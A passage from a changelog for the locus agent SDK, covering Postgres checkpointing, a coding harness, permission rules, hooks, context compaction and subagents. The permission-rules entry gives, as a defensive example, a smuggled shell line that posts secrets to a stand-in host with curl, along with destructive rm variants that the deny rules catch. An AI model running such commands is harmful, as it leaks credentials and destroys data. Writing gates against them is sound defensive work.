  another's.** Every row carries its tenant and Row-Level Security admits only
  the tenant pinned for the transaction (`locus.tenant`, the setting `PgMemory`
  uses), on read and write, `FORCE`d for the owner too; every query also
  filters on it. The tenant comes from a `tenant_scope()` block, a
  `tenant_of(thread_id)` callable, or `tenant=`; a `tenant_of` that cannot place
  a thread fails the call. A save is one statement (the upsert, and with
  `keep_checkpoints=N` the thread's pruning) where the generic
  `postgresql_checkpointer()` adapter makes four round trips. The schema is
  probed before any DDL, so a role with no `CREATE` works against a table a
  migration made (`PgCheckpointer.ddl()` gives the statements,
  `create_schema=False` never runs any). Per tenant: `vacuum()`,
  `purge_messages()` and `forget_tenant()`. See
  [`docs/pg-checkpointer.md`](docs/pg-checkpointer.md).
- **Per-message retention, so a thread used every day stops growing.**
  `locus.memory.retention` stamps each message the first time it is
  checkpointed (`Message.metadata["locus_at"]`, never sent to a provider) and
  drops whole exchanges older than a cut-off, keeping system messages and
  anything unstamped. `PgCheckpointer(message_retention=...)` trims at every
  save and `purge_messages(older_than)` rewrites idle threads in place;
  `RetainedCheckpointer(inner, max_age=...)` gives any checkpointer, the local
  `MemoryCheckpointer` and `FileCheckpointer` included, the same trim on save.
- **Durable `StateGraph` runs on DBOS** (`locus.durable.dbos`). A graph runs
  the way an agent already does: in segments, each at most once, with the
  workflow waiting durably at every `interrupt()` for the value to resume
  with — a person's decision, a job's result from another machine — across
  process restarts. `register_graphs`, `start_graph_run`, `pending_interrupt`
  (the pausing node and its payload), `resume_graph`, the `LocusGraphRun`
  workflow and the `locus_run_graph_segment` step; `GraphSegmentOutcome` says
  where a segment left the run (`done`, `paused`, `failed`). Each segment runs
  with its own copy of the graph's config, so one registered graph serves any
  number of runs at once. The engine-independent segment is
  `locus.durable.segments.run_graph`. Local default: DBOS on SQLite and a file
  checkpointer; in production both in Postgres. DBOS's and the checkpointer's
  tables carry no tenant column, so a multi-tenant caller keeps tenant data
  under its own row-level security, puts only ids in graph state, and keys
  thread and workflow ids per tenant.

### Changed

- **A playbook's progress belongs to the run, not to the Agent.**
  `PlaybookEnforcerHook` (and so `Agent(playbook=...)`) keeps one enforcer per
  run id, in a most-recently-used map bounded by `max_runs` (1024). Two users
  on one Agent no longer advance, or violate, each other's plan, and a second
  run starts the playbook at step one rather than where the last run left it.
  A run paused for approval and resumed in the same process keeps its run id,
  and with it its place in the plan. `hook.enforcer` is the most recent run's,
  which is what it showed before for runs one at a time; pass
  `scope="agent"` for the old single plan. To keep one plan across runs,
  install the hook yourself instead of passing `playbook=`:

  ```python
  from locus.playbooks.hook import PlaybookEnforcerHook

  # 2.20: Agent(..., playbook=pb)
  agent = Agent(..., hooks=[PlaybookEnforcerHook(pb, scope="agent")])
  ```

- **A recall costs two store calls.** `LLMMemoryManager.retrieve` reads every
  memory type of every recalled namespace with one `search_many` for the
  ranking and one for the recency top-up. On `PgMemory` that is 2
  transactions and 4 statements instead of 8 and 16. Results are the same:
  matches are interleaved rank by rank and topped up by recency. A store whose
  `search_many` fails falls back to the per-namespace path. Pruning to
  `max_memories` reads a type with one `search` instead of `list_keys` plus a
  `get` per key.
- **`locus-sdk[pgvector]` installs numpy.** `PgMemory`'s HRR encoding needs
  numpy. Without it, rows were stored with no vector and recall quietly became
  a substring match. Now `PgMemory` raises a `RuntimeWarning` when it is built
  without numpy and without an embedder, and logs a warning the first time a
  search degrades to `ILIKE`. Its missing-driver error now names
  `locus-sdk[pgvector]`.

### Fixed

- **A skill activated in one run no longer widens another run's tools.**
  `SkillsPlugin` kept one activation list for every run it served, so a skill
  the model activated through the `skills` tool stayed in
  `allowed_tools()` for every later and concurrent run of a shared Agent.
  Routed and model-activated skills are now per run and dropped when the run
  ends; `allowed_tools(run_id)` reads one run's, and `activated_skills` still
  reports the most recent run's.
- **`PostgreSQLBackend` no longer needs `CREATE` when its table exists.** It ran
  `CREATE SCHEMA IF NOT EXISTS` on first use, which Postgres refuses without
  `CREATE` on the database even when the schema is there; it now probes for the
  table first and runs no DDL when it finds it.

## [2.20.0] - 2026-10-06

### Added

- **`locus.harness`: a coding harness written once, run on any workspace.**
  The tools every coding agent converges on — `read`, `write`, `edit`,
  `multi_edit`, `apply_patch`, `glob`, `grep`, `ls`, `bash` with
  `bash_output` / `write_stdin` / `kill_shell` for background commands,
  `notebook_edit`, `todo_write` / `todo_read` — written against one
  `WorkspaceBackend` protocol (an extension of the deepagent
  `BackendProtocol` with bytes, stat, windowed reads, `exec` and background
  jobs). Four backends: `LocalBackend` (the host, files confined to a root,
  commands in their own process groups, labelled `UNISOLATED: host shell`),
  `MemoryBackend` (files only, for tests), `SessionBackend` (any sandbox that
  can run a command and move a file, through a three-method `SessionLike`
  adapter; background commands are process groups the sandbox owns) and
  `OpenShellBackend` (an NVIDIA OpenShell sandbox, files over `exec`, the
  gateway's `execution_timeout`; `pip install "locus-sdk[openshell]"`).
  The behaviour is locus-code's: read-before-edit with a staleness check on
  the content hash, CRLF kept, near-miss edits matched and reported, head and
  tail output with the full text spillable to a `ToolResultStore`, a
  command that outlives its timeout kept under a handle.
- **The single-gate rule.** Tool bodies never call a gate.
  `build_harness(backend, wrap=...)` applies one `wrap(tool, action_spec)` to
  every tool — `locus.control.gate_tool` locally, the gateway's own gate
  remotely — and `locus.harness.labels` derives each call's `Action`:
  `workspace.read` / `workspace.write` / `workspace.exec` / `network`, with
  shell lines classified by `classify_command` into tags such as
  `exec:destructive`, `exec:vcs-push`, `exec:network`, `exec:check` and
  `exec:unparsed` (an unparseable line fails closed). `wrap=None` builds
  ungated tools and logs a warning when they include a host shell.
  `Harness.preview(name, args)` shows a file change's diff without writing.
- **`ExecRecord` evidence for every command**: command and output by
  SHA-256, exit status, duration, timeout, truncation and the backend label,
  emitted as `harness.exec` on the event bus and to an `on_exec` sink.

## [2.19.0] - 2026-10-06

### Added

- **`ModelRetryConfig(retry_unclassified=True)`** also retries failures the
  classifier cannot place, with the same backoff. Off by default, since such an
  exception is as likely a bug in a hook as a provider failure.
- **Malformed tool-call arguments go back to the model.** A tool call whose
  arguments are not JSON no longer runs with `{}`: the tool is skipped and the
  model gets an error that asks it to resend the call as a valid JSON object.
  The raw text is kept on `ToolCall.malformed_arguments`. Covers the OpenAI
  chat-completions adapter, streaming and not.

- **`locus.models.profiles.profile_for(model)`** returns a frozen
  `ModelProfile`: context window, output cap, native and parallel tool
  calling, how reasoning is requested (`adaptive`, `budget_tokens`,
  `reasoning_effort`, `thinking_budget`, `enable_thinking`), prompt caching,
  vision, the edit format the model handles best (`apply_patch` for the GPT
  family, `str_replace` otherwise), a prompt variant and the tool-call markup
  the model leaks as text (`leaked_tool_call_formats`). Families: claude,
  gpt, gemini, qwen, deepseek, kimi, glm, llama, mistral and a conservative
  default.
  Window, output cap and caching come from `locus.models.metadata`; overrides
  by id or glob come from `overrides=` or a JSON file named by
  `LOCUS_MODEL_PROFILES`, and an unknown field in one is an error. The
  profile describes a model; nothing changes behaviour because of it except
  the image routing below and the leaked tool-call recovery under Fixed.
- **Metadata for current models**: `gpt-5.5`, `gpt-5.5-mini`, `gpt-5.5-nano`,
  and Claude Fable 5.1 / 5, Opus 5.5 / 5 / 4.8 / 4.7 / 4.6, Sonnet 5.5 / 5 /
  4.6 and Haiku 4.5, with list prices — so `max_cost_usd` works on them
  instead of refusing to start. `metadata_for` also resolves a dated snapshot
  (`-20250929`, `-2025-09-29`, `@20251101`) or a `-latest` alias to its base
  record; no other suffix is stripped, so `gpt-5.6` never borrows `gpt-5`'s
  price.
- **`TerminateEvent.cost_usd`** (USD, `None` when the model is unpriced),
  **cache tokens in `TerminateEvent.usage`** (`cache_read_input_tokens`,
  `cache_creation_input_tokens`, present only when non-zero), and
  **`TerminateEvent.error`**, the failure's text when `reason == "error"`. A
  resumed or continued segment that fails now emits that error termination
  too; it used to raise without one.
- **Images in user messages.** A user turn carrying `encode_image` segments
  is sent as text and image parts on Anthropic, OpenAI chat-completions and
  the Responses API; Bedrock sends a placeholder instead of the base64 text.
  On chat-completions a tool result's images (which a tool message cannot
  hold) now follow the tool batch in a user message when the model's profile
  says it can see; a text-only model keeps getting the placeholder.
- **`locus.tools.structured_output.StructuredOutputTool(schema)`** holds a
  turn to a final answer that matches a JSON Schema document, for callers
  that have a schema rather than a Pydantic model and drive `run()` (a CLI's
  `--json-schema`, an API taking a schema per request). The model delivers
  the answer as the arguments of a tool whose parameters are the schema. A
  call that does not validate comes back as a tool error listing every
  offending path, and a turn that tries to end without a valid call is sent
  back by a `final_answer_verifier` (`agent_options()`; `max_reminders`
  replans). `value_from(executions)` reads the answer back, and
  `load_schema(source)` takes inline JSON or a file path. A non-object
  top-level schema is wrapped as `{"value": ...}` and unwrapped on the way
  out. The tool is deliberately not a terminal tool, because the loop stops on
  a terminal tool even when the call failed.
- **`locus.core.json_schema.validate(value, schema)`** — a dependency-free
  validator for the JSON Schema keywords structured output uses (types,
  enum/const, object and array constraints, string and number bounds,
  combinators, `if`/`then`/`else`, local `$ref`). It returns path-prefixed
  messages; `check_schema` rejects an unusable schema up front.
- **`locus.agent.tasks.task_tool`: delegation as a tool.** The `task` tool
  coding agents converge on (Claude Code's `Agent`, Codex's `spawn_agent`,
  opencode's `task`), built on `run_subagent`'s plumbing. Each call runs a
  subagent of a named type in its own conversation and returns its final
  answer plus a `task_id`; passing the `task_id` back continues that
  subagent's conversation instead of starting cold. Several calls in one turn
  run in parallel. A type's tools are chosen from a pool the harness passes
  (normally the parent's own tools) and can only narrow it; the calling
  agent's hooks run inside the subagent unless `inherit_hooks=False`; nesting
  stops at `max_depth` (default 2). `TaskRegistry` holds a session's
  resumable subagents, least recently used dropped past 64.
- **`locus.agent.subagent.Subagent`**: a child agent that keeps its
  conversation under a `task_id`, so `send()` is a new turn on it. Each turn
  gets the accounting `run_subagent` gives — usage, cancellation, budgets,
  live events. `SubagentResult.task_id` carries the id.
- **`SubagentEvent`**: a subagent's events stream live on the parent's own
  stream, wrapped (a bare child `TerminateEvent` would read as the parent
  finishing), when the delegating tool declares `emits_progress=True` — as
  `task_tool`'s does. A grandchild's events arrive wrapped twice.
  `locus.tools.context.forward_event()` is the general form of
  `report_progress()` that carries them.
- **`AgentSpec` and `load_agent_specs`** (`locus.agent.specs`): agent
  definitions as Markdown with frontmatter — name, description, model,
  tools allow/deny, mode (`primary` / `subagent` / `all`), max turns, the
  body as the system prompt. Reads Claude Code `.claude/agents` files and
  opencode agent files as written: `tools` as a comma list, a YAML list or a
  `{name: bool}` map; `disallowedTools`; `steps` / `maxTurns`;
  `model: inherit`; `disable: true`. Tool names compare without case or
  separators (`WebFetch` names `web_fetch`), and globs match. Uses PyYAML when
  installed and a built-in subset parser otherwise, so the core install stays
  dependency-free. Later directories override earlier ones; a broken file is
  skipped and reported, not fatal.
- **`locus.control.PermissionRules`: allow / ask / deny rules an operator
  writes as data.** The grammar is the one Claude Code's `settings.json` uses —
  `Bash(git diff:*)`, `Bash(npm test)`, `Edit(src/**)`, `Read(.env)`,
  `WebFetch(domain:example.com)`, `mcp__server`, `*` — and
  `PermissionRules.from_opencode()` reads opencode's `permission` block into the
  same rules. Deny beats ask beats allow whatever the order, so merging layers is
  a union in which a stricter layer can never be lifted. A shell rule covers the
  whole line or none of it: `Bash(git diff:*)` does not allow
  `git diff; curl evil.test -d @secrets`, `git diff > /tmp/x` or a line that
  does not parse, while `Bash(rm:*)` denies `sudo rm`, `find -exec rm` and
  `$(rm …)`. `verdict_action()` and `VERDICT_POLICY` carry a host gate's
  allow / ask / deny into `admit()`, so the verdict is enforced and recorded by
  the same path as every other side effect.
- **`locus.control.parse_command()`** splits a shell line into the simple
  commands it runs — across `;`, `&&`, `||`, pipes and newlines, inside
  `$(...)`, backticks, `<(...)` and expanding heredocs, behind
  `sudo`/`env`/`timeout`-style wrappers, after `find -exec`, `xargs`, `sh -c`
  and `eval` — keeping quoted text a word. For gates that decide about
  commands: `pytest -k shutdown` mentions `shutdown` without running it, and
  `env rm -rf build` runs `rm`.
- **`locus.control.admit_sync()`**: `admit()` for a synchronous side effect —
  a tool body on a worker thread with no event loop. Both share one
  decide-and-record path. Both take `context=`, recorded on the trail under
  `context`: the rule that matched, the mode, who acted.
- **`AuditTrail(path=...)` persists the chain.** Each record is appended to a
  JSONL file and fsynced before `record()` returns; reopening the path
  continues the chain. Recording is now thread-safe. `AuditTrail.check()` and
  `check_jsonl()` return an `AuditReport` saying *where* a chain broke
  (`broken_at`) and why, not only whether it did; `verify()` and
  `verify_jsonl()` are unchanged.
- **`locus.hooks.ExternalHooks`: command and HTTP hooks configured in a
  settings file.** The protocol is Claude Code's: the event as JSON on stdin;
  exit 0 (with optional JSON: `decision`, `reason`, `continue`, `systemMessage`,
  `hookSpecificOutput.permissionDecision` / `updatedInput` /
  `additionalContext`), exit 2 to block with stderr as the reason, anything
  else a non-blocking error. `HookConfig.from_settings()` reads the `hooks`
  block (matchers are case-insensitive full-match regexes over the tool name),
  with a per-hook `timeout` that kills the hook's whole process group.
  `PreToolUse` can deny a call, rewrite its arguments, or hand an allow / ask to
  the host's gate (`on_permission`); `PostToolUse` appends a block reason or
  context to the result the model reads; `UserPromptSubmit` adds context or
  raises `HookBlockedError`. **`Stop` and `SubagentStop` can block**:
  `ExternalHooks.verifier()` is a `final_answer_verifier`, so a hook that says
  the work is not done sends its reason back to the model and the loop goes on —
  "verify before finishing" enforced rather than asked for. `SessionStart`,
  `SessionEnd`, `PreCompact` and `Notification` are fired by the host with
  `ExternalHooks.run()`. Every execution, including one the host's `guard`
  refused, is reported to `on_run` as a `HookRun` for streaming and auditing.
- **`AgentConfig.context_window`** and the **`LOCUS_CONTEXT_WINDOW`**
  environment variable name a model's input window, so a model the metadata
  table does not know — a fine-tune or any self-hosted model behind vLLM,
  LiteLLM or another OpenAI-compatible gateway — gets the token-counting
  default (`LLMCompactor`) instead of a message window that one large tool
  output can overflow. Precedence: an explicit `conversation_manager`, then
  `context_window`, then the environment variable, then model metadata, then
  a `context_window` / `context_length` the model object (or its config)
  reports. An invalid environment value is ignored with a warning, and
  falling back to the message window now logs, once per model, which knobs
  name the window.
- **`locus.models.metadata.discover_context_length(base_url, model)`** reads
  the window a server lists on `/models` (vLLM's `max_model_len`, or
  `context_length`) and registers it, keeping any registered prices. It is an
  explicit async call: agent construction stays offline.
- **Text tool calls are off by default and never parsed out of prose.** A
  final answer such as ``run bash(command="pytest") to verify`` used to be
  parsed into a real ``bash`` call and executed, and ``read(path)`` ran as
  ``read({})``. The new ``AgentConfig.text_tool_calls`` (``"auto"`` |
  ``"on"`` | ``"off"``) decides whether the message body is parsed at all;
  ``"auto"``, the default, parses only for a model that declares
  ``supports_native_tool_calls = False``. When parsing is on, only
  unambiguous shapes count: a message that is entirely JSON call objects or
  ``name(key=value)`` lines, a ``json`` / ``tool_call`` / ``tool_code``
  fence, or a ``<tool_call>`` tag. Call syntax needs keyword arguments that
  are Python literals declared in the tool's schema; a positional or
  undeclared argument rejects the call instead of being dropped. Agents on
  a server that returns calls as text (no tool parser) set
  ``text_tool_calls="on"``; the rogue demo's local mode does.

- **`FileCheckpointer` as a session store**: `list_threads(limit, pattern)`
  returns thread ids newest first, as they were saved (not the sanitised
  directory names); `list_with_metadata(limit)` lists checkpoints across
  threads without loading their state; `vacuum(older_than_days)` deletes old
  checkpoints and the threads they leave empty; and
  `max_checkpoints_per_thread` keeps only a thread's newest N checkpoints.
- **`Agent.continue_turn(thread_id)`** continues a turn that stopped before
  it finished — a process killed mid-turn — from the thread's latest
  checkpoint. Unlike `run()`, it adds no user message: the iteration count
  and budgets carry on, and every call whose result is in the checkpoint
  stays done. A call the checkpoint holds without a result is answered with
  an error saying its outcome is unknown, never re-run. A thread paused on an
  in-process interrupt is still answered with `resume()`.
- **Loop-level retry of transient model-call failures (`AgentConfig.model_retry`).**
  A 429, a 5xx, a dropped connection or a timeout on any model call used to
  end the run with `TerminateEvent(reason="error")` once the provider client
  had spent its own retries, which a long autonomous run is all but certain
  to hit. The loop now re-issues the call with exponential backoff and full
  jitter (1 s doubling to 60 s, 6 retries, within a 300 s budget by default),
  waiting what the provider's `retry-after` / `retry-after-ms` asks for when
  it sends one. Context-length overflows, validation errors, auth and billing
  failures, and anything the failover classifier cannot place fail at once.
  Each retry emits a `ModelRetryEvent` (`attempt`, `delay_seconds`, `reason`,
  `status_code`, `error`, `from_retry_after`) — live between chunks with
  `stream_tokens=True`, otherwise once the call returns or fails. A streamed
  call is not retried once a chunk has reached the caller, nor is a cancelled
  run. `model_retry=False` restores the old behaviour.
- **`locus.tools.text_edit`** — find-and-replace for file-editing tools that
  survives a model's near misses. `apply_edit(content, old, new,
  replace_all=False)` tries `exact`, `line_trimmed` (indentation, tabs for
  spaces, trailing whitespace), `whitespace_normalized` (spacing between
  tokens), `escape_normalized` (quotes escaped one level too deep) and
  `block_anchor` (first and last lines match, middle at least 75% similar),
  strictest first. Every reading must be unique: a strategy that finds two
  places refuses the edit instead of falling through to a looser one.
  CRLF files are matched with CRLF, `new` is re-indented to the file's
  indentation, and a miss raises `EditMatchError` with the closest region of
  the file, numbered. `EditOutcome.strategy` says which reading matched.
- **Summarising context compaction** (`locus.memory.compaction.ContextCompactor`),
  the new default for an agent whose context window is known, so a long
  autonomous run (hours, hundreds of tool calls) keeps working when its
  context fills. Before each model call the loop measures the request (the
  provider's reported usage when it has one, messages plus tool definitions
  otherwise); at `trigger_fraction` (0.9) of the window minus
  `reserved_tokens` (default `min(20_000, window // 5)`) it first clears tool
  outputs older than the newest `tool_output_keep_tokens` (default
  `min(40_000, usable // 4)`) to a one-line stub naming the call, and when
  that does not free a tenth of the window, has the agent's own model (or
  `summary_model`) write a summary for continuation — goal and constraints,
  decisions, files and their state, what was verified, what is left, open
  problems, the next step — built on the previous summary. The system prompt,
  the task message, the latest user message, memory blocks and the last
  `tail_turns` (6) turns stay verbatim, no tool call is separated from its
  result, and the run carries on from the summary by itself. The compacted
  history replaces the state's, so checkpoints and the next turn start from
  it. Configure with `AgentConfig.compaction` (`CompactionConfig`);
  `compaction=False` keeps the previous prune-and-tail behaviour with no
  model calls of its own.
- **`context_exhausted` stop reason.** A compaction that cannot bring the
  request under the threshold, or a summary needed again within
  `min_iterations_between_summaries` (3) iterations of the last, ends the run
  with `context_exhausted` and a message saying why, instead of compacting in
  a loop.
- **`CompactionEvent`** on the event stream (stage, tokens before and after,
  threshold, the summary) and `agent.context.compacted` on the observability
  bus; **`on_before_compaction`** hook (`BeforeCompactionEvent`) sees the full
  history before it is compacted and can add summary instructions or skip it.
- **`locus.agent.CompletionCheck`**, a `final_answer_verifier` that sends a
  run back to work when it stops before the work is done. Open-weight models
  often end a turn on the announcement of their next step ("Let me first
  check the conftest and the specific test area:") without the tool call, and
  the loop took that for the answer. The check sends the model a short
  continuation note when the reply announces an untaken step
  (`announced_step`: a trailing colon, or a last sentence like "Let me…",
  "I'll…", "Next, I…", in English and nine other languages; conservative,
  tested on a corpus of real final answers), when the caller's
  `needs_changes` signal says the task wanted changes that were not made and
  the reply does not say why (`explains_no_change`), and, opt-in, once per
  run when files were edited and no check ran afterwards (`edits_unchecked`).
  At most `max_nudges` (3) per run, never twice in a row for the same reason
  without a tool call in between. `agent_options()` gives the `Agent`
  arguments; `requests_changes(prompt)` is a heuristic for "this task asks
  for changes".
- **`Continuation`**: a verifier may return one (a `str` with a `reason`) to
  send the model back to unfinished work instead of rejecting its answer. The
  reply stays in the conversation as an ordinary assistant message and the
  note follows as an automated user-role message, both kept in checkpoints
  (a rejected answer is turn-only). `FinalAnswerVerificationEvent` gains
  `continuation` and `reason`. A nudged turn is a model call like any other:
  it counts against `max_iterations` and every budget.
- **`locus.agent.chain_verifiers(*verifiers)`** runs several final-answer
  verifiers as one (the first rejection decides; `None` entries are skipped),
  and `max_replans_for(...)` sums their replans, so a completion check, a
  structured-output reminder and a `Stop` hook can all hold one agent.

- **`locus.core.loops.detect_tool_loop`** and **`ToolLoop`**: the tool-loop
  detector as a function over a run's steps, with `AgentState.tool_loop`,
  `AgentConfig.tool_loop_read_only_threshold` and
  `AgentConfig.tool_loop_read_only_tools`. A `tool_loop_warning`
  `CustomEvent` marks the point where the model was warned.
- **`CompletionCheck(insist_on_changes=True)`** sends a `no_changes` stop
  back every time, up to `max_nudges`, until files change or the reply says
  why none needed to, instead of accepting the second such stop in a row. For
  unattended runs, where a model answering "make the changes" with more prose
  has not chosen anything.
- **Prompt caching through OpenRouter, and a rolling cache breakpoint.**
  `AnthropicModel(prompt_cache=True)` now marks the end of the conversation
  too (the last block of the request, and the user turn before it when a
  slot is free; four `cache_control` markers at most), so each request reads
  the previous one's history from the cache instead of only the instructions
  and tools. The endpoint comes from `base_url`, else `ANTHROPIC_BASE_URL`;
  `auth_token` (else `ANTHROPIC_AUTH_TOKEN`) is sent as a bearer token, and
  with one an `ANTHROPIC_API_KEY` from the environment is never sent along.
  Against `https://openrouter.ai/api` a Claude id is sent as OpenRouter's
  slug (`claude-sonnet-5-5` as `anthropic/claude-sonnet-5.5`), and
  `metadata_for` resolves that slug to the Claude record.
- **Cache and provider cost on every run.** The OpenAI-compatible binding
  keeps `prompt_tokens_details.cached_tokens` (and OpenRouter's
  `cache_write_tokens`) as `cached_tokens` / `cache_write_tokens` in usage —
  inside `prompt_tokens`, unlike Anthropic's `cache_read_input_tokens` — and
  the cost a provider reports (OpenRouter's `usage.cost`) as
  `ModelResponse.cost_usd` / `ModelChunkEvent.cost_usd`. Both reach
  `TerminateEvent` (`usage["cached_tokens"]`, `reported_cost_usd`),
  subagents' spend included. `AgentState.with_response_usage` records a
  response's whole usage block.
- **`AgentConfig.budget_nudge_at`** (default `0.8`): once a run has used that
  fraction of a budget — `token_budget`, `max_cost_usd`,
  `time_budget_seconds`, or a `max_iterations` of 10 or more — the model gets
  one appended note to converge (finish the change in progress, verify it,
  report; the task still has to be done) and a `budget_nudge` `CustomEvent`
  is emitted. `None` turns it off.
- **`AgentSpec.token_budget`** (frontmatter `token_budget`, `tokenBudget` or
  `max_tokens`) caps what one delegated task of that type may spend; the
  `task` tool gives it to the subagent, the smaller of it and any
  `token_budget` in `agent_kwargs`.
- **`locus.tools.action_fusion`** lets a file-changing tool take an optional
  `then_run: {command, timeout?}` and run that command once the change has
  landed, returning one result: the change's report, then `[then_run] $ cmd`
  with the command's exit code and output. The command is skipped (marked
  `[then_run skipped]`, with the reason) when the change failed, when a written
  file's SHA-256 no longer matches what was written, or when the host refuses
  it. `FileLocks` holds one lock per canonical path, from a thread or a
  coroutine, so two fused calls on one file never interleave. `fuse()` takes
  the host's own shell runner, so the gate, hooks and limits of its shell tool
  apply unchanged; `fusable(tool, enabled=)` adds or hides the argument in the
  tool's schema. The mechanism is SoL-Pi's (NVIDIA, arXiv 2609.20519),
  reimplemented.
- **`locus.observability.mechanisms.MechanismLedger`**: a per-run record of
  the harness mechanisms that fired — name, whether it triggered, steps and
  tokens or bytes saved (estimates), outcome — in memory and as JSONL, with
  `summary()` counters per mechanism for one-change-at-a-time ablations.
  `record_mechanism()` writes to the ledger bound with `bind_ledger()` and is
  a no-op without one. Recorded: fused calls, leaked tool-call recoveries, and,
  through `observe(event)`, completion-check continuations, compactions and
  tool-loop warnings.
- **`ExternalHooks.pre_tool_use()` / `post_tool_use()`** run `PreToolUse` and
  `PostToolUse` for a call a tool makes inside its own body — a fused edit's
  command is seen by the hooks as `bash`, with the same deny, rewritten input
  and gate verdict a standalone call gets. `ToolCallVerdict` is what
  `pre_tool_use()` returns.
- **ObservationPack** (`AgentConfig.observation_pack`, off by default;
  `True` or an `ObservationPackConfig`), adapted from SoL-Pi
  (arXiv 2609.20519, MIT). A text tool output over `threshold_bytes` (10 KiB)
  is sent whole in its first `full_sends` (2) requests; after that the
  *request* shows a placeholder — an id, its size and about a kilobyte of its
  first and last lines — while the run's state and checkpoints keep the full
  output. The exact bytes go to a content-addressed archive per session
  (`<directory>/<thread>/observation-pack/`), and the `obs_recall` tool,
  registered with it, pages them back by byte offset or line (16 KB / 400
  lines a call). Swaps are batched against the prompt cache: due outputs
  wait until together they free `min_batch_bytes` (32 KiB) and the
  cache-read savings over the expected rest of the run (the requests so far,
  capped at those left before compaction) beat rewriting the cached suffix,
  or until the prefix breaks anyway, when they go for free; the prices are
  `cache_read_cost` / `cache_write_cost` (`SwapCostModel`). The context
  compaction measures is the one sent, so swapped outputs no longer bring a
  compaction closer; compaction clears outputs into stubs naming their
  archive id instead of lossy ones, and a summary lists the ids of the
  outputs it folded (carried into the next summary). Any failure sends the
  full output. Swaps, recalls and bytes saved are counted in
  `agent.observation_pack.stats(thread_id)`, recorded in the run's
  `MechanismLedger` as `observation_pack` (swap batches, bytes not resent
  per request, recalls, recallable clears, fail-opens), announced as
  `observation_pack` `CustomEvent`s and logged to the session's
  `ledger.jsonl`.
- **ObservationPack loses nothing to the per-result cap, and covers
  subagents.** With the pack on, `max_tool_result_length` no longer cuts a
  tool output before the pack sees it: up to
  `ObservationPackConfig.max_inline_chars` (128,000 characters, at most an
  eighth of a known window) goes whole, and a larger output is archived whole
  on arrival and sent cut around a pointer naming its archive id and the byte
  offset of the cut, so `obs_recall` reads exactly what was left out. The cap
  still applies with the pack off, when archiving fails, with images, or with
  a `tool_result_store`. A subagent started by a run with the pack (the
  `task` tool, `run_subagent`, `Subagent`) gets the parent's settings and
  `obs_recall`, archives under `<session>/subagents/<task>/`, and its ledger
  rows carry its name; an explicit `observation_pack=` from the caller wins.
  `docs/observation-pack.md` describes the mechanism and its status.

- **Loop-level retry of transient model-call failures (`AgentConfig.model_retry`).**
  A 429, a 5xx, a dropped connection or a timeout on any model call used to
  end the run with `TerminateEvent(reason="error")` once the provider client
  had spent its own retries, which a long autonomous run is all but certain
  to hit. The loop now re-issues the call with exponential backoff and full
  jitter (1 s doubling to 60 s, 6 retries, within a 300 s budget by default),
  waiting what the provider's `retry-after` / `retry-after-ms` asks for when
  it sends one. Context-length overflows, validation errors, auth and billing
  failures, and anything the failover classifier cannot place fail at once.
  Each retry emits a `ModelRetryEvent` (`attempt`, `delay_seconds`, `reason`,
  `status_code`, `error`, `from_retry_after`) — live between chunks with
  `stream_tokens=True`, otherwise once the call returns or fails. A streamed
  call is not retried once a chunk has reached the caller, nor is a cancelled
  run. `model_retry=False` restores the old behaviour.

### Changed

- **A summary that fails is retried with shorter input.** The second summary
  attempt shortens each folded message to its first and last 2,000 characters,
  so an over-size failure can succeed. Before, both attempts sent identical input.

- **History is append-only between compactions**, so a provider's prefix
  cache keeps serving it (`tests/unit/test_cache_prefix.py` checks every
  request of scripted sessions against the one before, in Locus's messages
  and on the OpenAI and Anthropic wire). A recalled-memory block now goes
  right after the turn's prompt instead of after the system prompt: it
  changes every turn, and at the front it made every turn resend the whole
  conversation uncached. `SlidingWindowManager` keeps a mid-run system note
  where it was written instead of moving it to the front, and slides in
  steps (`slide_step`; the agent's default window uses a quarter of its
  size) rather than one message per request; `LLMCompactor` moves its
  tool-output and tail cuts in steps too (`slide_step`, 8 by default in the
  agent).
- **The `task` tool asks for less and gets more back.** Its description says
  to delegate broad searches across many files, not reading a few known
  files, and to work from the subagent's path:line citations; the default
  subagent prompt asks for `path:start-end` with the lines that answer the
  question quoted, so the parent does not read the same files again, and to
  stop as soon as it can answer.

- **A subagent shares its parent's budgets.** A child started from a running
  agent gets the smaller of its own limit and what the parent has left of
  `time_budget_seconds`, `token_budget` and, when the child's model is
  priced, `max_cost_usd`; one started with nothing left returns at once with
  that budget as its stop reason, without calling its model. A child's spend
  now folds into the parent's at the child's own prices when they are known,
  rather than the parent's.
- **An oversized tool result keeps its head and its tail.** Past
  `max_tool_result_length`, the loop used to keep the first N characters, so
  a test run, build or lint lost its verdict: the failing test and the
  `1 failed, 39999 passed` summary are printed last. The cut now keeps the
  first 40% and the last 60% of the budget, with a marker between them —
  `[OUTPUT TRUNCATED — 38123 of 40123 chars cut; first 800 and last 1200 kept]`.
  The new `AgentConfig.tool_result_head_fraction` sets the split; `1.0` keeps
  only the head, as before. The marker still starts `[OUTPUT TRUNCATED`, but
  its wording changed, so code matching `original: N chars` needs updating.

- `checkpoint_every_n_iterations` also applies to resumed and continued
  segments (`resume()`, `continue_turn()`), which previously saved only at
  the end.
- **Per-iteration checkpoints are on by default where they leave nothing
  behind.** `checkpoint_every_n_iterations` now defaults to `None`: `1` for a
  run with a `thread_id` on a checkpointer that can delete a single
  checkpoint (`BaseCheckpointer.deletes_single_checkpoints`, true for the
  memory, file, HTTP, S3 and storage-adapter backends), `0` otherwise — a
  thread-less run, or a backend such as `DeltaCheckpointer` whose saves
  depend on each other. Each iteration save records its id in the state, and
  the turn's final save deletes them all, including saves made by a process
  that was killed before finishing the turn. A kill loses at most the
  iteration in flight, while `get_state_history`, `fork` and storage see one
  checkpoint per turn, as before. `keep_iteration_checkpoints=True` keeps them
  as history; an explicit `0` restores per-turn saves only.
- **A new turn on a thread whose last turn was killed mid-call** answers the
  calls left without a result with the same "outcome unknown" error
  `continue_turn()` uses, instead of sending the provider a tool call with no
  result, which it rejects.
- **`FileCheckpointer` writes atomically and survives a torn file.** Each
  checkpoint is written beside its target and renamed into place, so a kill
  mid-write leaves the previous checkpoint intact; a file that does not parse
  is skipped with a warning instead of making the thread unloadable, and
  loading a thread's latest state falls back to the newest one that parses.
  Listing a thread's checkpoints reads only each file's head and tail rather
  than parsing every saved conversation in full.
- The deepagent `StateBackend` and `FilesystemBackend` read `edit_file`'s
  `old_str` through `apply_edit`, so a snippet with the wrong indentation or
  spacing now edits instead of failing, and a miss names the closest region.
  The `not found` / `matches N times` messages are unchanged.
- An agent with a known context window now summarises older history when
  clearing tool output is not enough, which costs a model call per summary
  (counted against token and cost budgets). Set `compaction=False` for the
  previous behaviour.

